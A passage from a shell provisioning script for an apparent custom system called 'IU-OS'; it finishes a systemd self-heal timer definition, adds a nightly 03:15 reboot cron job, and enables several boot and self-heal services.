OnBootSec=45s
OnUnitActiveSec=60s
[Install]
WantedBy=timers.target
HEAL_TMR

echo "15 3 * * * root /sbin/reboot" > /etc/cron.d/iu-nightly-reboot
chmod 644 /etc/cron.d/iu-nightly-reboot

systemctl daemon-reload 2>/dev/null || true
systemctl enable iu-firstboot.service iu-silicon-dna.service iu-selfheal.timer 2>/dev/null || true

echo "[+] IU-OS TETHERED SILICON MASTER READY."
